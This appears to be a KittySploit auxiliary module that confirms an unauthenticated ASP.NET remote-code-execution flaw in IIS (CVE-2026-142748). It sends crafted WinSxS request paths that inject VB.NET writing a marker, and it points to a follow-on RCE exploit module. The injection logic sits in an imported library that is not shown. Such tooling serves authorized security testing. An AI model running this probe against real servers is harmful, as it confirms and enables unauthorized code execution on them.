#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-142748 (NemesIIS) — full PoC probe with WinSxS vehicle options."""

from __future__ import annotations

import hashlib
import re

from kittysploit import *
from lib.protocols.http.http_client import Http_client
from lib.exploit.nemesiis_cve_2026_142748 import Nemesiis_iis


class Module(Auxiliary, Http_client, Nemesiis_iis):
    __info__ = {
        "name": "IIS NemesIIS CVE-2026-142748 ASP.NET RCE probe",
        "description": (
            "Full CVE-2026-142748 (NemesIIS) confirmation: iterates WinSxS ASP.NET page "
            "paths with injected VB.NET that writes NEMESIIS-RCE:<MachineName> and sets "
            "X-NemesIIS. Supports custom WinSxS directory names, page file, and nonce. "
            "Marker-only (no shell command). Authorized testing only."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-142748"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-142748",
            "https://www.cve.org/CVERecord?id=CVE-2026-142748",
        ],
        "tags": [
            "iis",
            "microsoft",
            "aspnet",
            "nemesiis",
            "rce",
            "unauth",
            "cve-2026-142748",
            "auxiliary",
        ],
        "modules": [
            "scanner/http/cve_2026_142748_detect",
            "exploits/windows/http/cve_2026_142748_rce",
        ],
        "agent": {
            "risk": "intrusive",
            "effects": ["network_probe", "active_exploitation"],
            "expected_requests": 20,
            "reversible": True,
            "approval_required": True,
            "produces": ["cve_indicator", "risk_signals", "vuln_proof"],
            "chain": {
                "suggested_followups": [
                    "exploits/windows/http/cve_2026_142748_rce",
                    "scanner/http/cve_2026_142748_detect",
                ],
            },
        },
    }

    winsxs_dir = OptString(
        "",
        "Single WinSxS folder name (overrides built-in list when set)",
        required=False,
        advanced=True,
    )
    winsxs_dirs = OptString(
        "",
        "Comma-separated WinSxS folder names (repeat --winsxs equivalent)",
        required=False,
        advanced=True,
    )
    page = OptString("default.aspx", "Page file inside WinSxS directory", required=False)
    nonce = OptString(
        "",
        "8 lowercase hex digits for X-NemesIIS header / fresh compile (random if empty)",
        required=False,
        advanced=True,
    )
    dry_run = OptBool(False, "Print crafted GET paths only", required=False, advanced=True)
    print_verbose = OptBool(False, "Print response headers and body preview per attempt", required=False)

    def _custom_winsxs(self):
        single = str(self.winsxs_dir or "").strip()
        if single:
            return [single]
        multi = str(self.winsxs_dirs or "").strip()
        if multi:
            return [part.strip() for part in multi.split(",") if part.strip()]
        return None

    def _nonce_value(self) -> str:
        value = str(self.nonce or "").strip()
        if value and not re.fullmatch(r"[0-9a-f]{8}", value):
            print_error("nonce must be 8 lowercase hex digits")
            return ""
        return value

    def run(self):
        host = self.nemesiis_resolve_host()
        if not host:
            print_error("No target host configured")
            return

        nonce = self._nonce_value()
        if self.nonce and not nonce:
            return

        target_url = self.nemesiis_target_url()
        page = str(self.page or "default.aspx").strip()
        custom = self._custom_winsxs()

        print_status(f"CVE-2026-142748 NemesIIS — target={target_url}")

        if self.dry_run:
            vehicles = self.nemesiis_default_vehicles(custom, page=page)
            for name, vehicle_page in vehicles:
                crafted = self.nemesiis_path_universal(
                    name, nonce or "00000000", page=vehicle_page
                )
                _, _, _, request = self.nemesiis_build_request(target_url, crafted)
                print_status("GET " + crafted[:200] + ("…" if len(crafted) > 200 else ""))
                print_info("request_sha256=" + hashlib.sha256(request).hexdigest())
            return

        def log(line: str) -> None:
            print_info(line)

        def verbose(detail: dict) -> None:
            if not self.print_verbose:
                return
            head = detail.get("response_head") or b""
            body = detail.get("response") or b""
            _, _, body_only = body.partition(b"\r\n\r\n")
            print_status(head.decode("latin-1", errors="replace"))
            print_info("body[" + str(len(body_only)) + "]: " + repr(body_only[:600]))
            print_info("status=" + str(detail.get("status") or ""))

        outcome = self.nemesiis_probe(
            target_url,
            nonce=nonce or None,
            winsxs_dirs=custom,
            page=page,
            log=log if self.print_verbose else None,
            verbose=verbose,
        )

        if outcome.vulnerable:
            if outcome.hostname:
                print_success(f"result=VULNERABLE marker=NEMESIIS-RCE:{outcome.hostname}")
            elif outcome.header_hit:
                print_success(f"result=VULNERABLE header=X-NemesIIS:{outcome.nonce}")
            self.set_info(
                severity="critical",
                cve="CVE-2026-142748",
                hostname=outcome.hostname or "",
                nonce=outcome.nonce,
                winsxs=outcome.winsxs or "",
                page=outcome.page or "",
            )
            return

        print_warning("result=not confirmed")
        if outcome.stopped_reason:
            print_info(outcome.stopped_reason)
        if outcome.runtime_description:
            print_info("runtime build: " + outcome.runtime_description)
        for note in outcome.notes:
            print_info(note)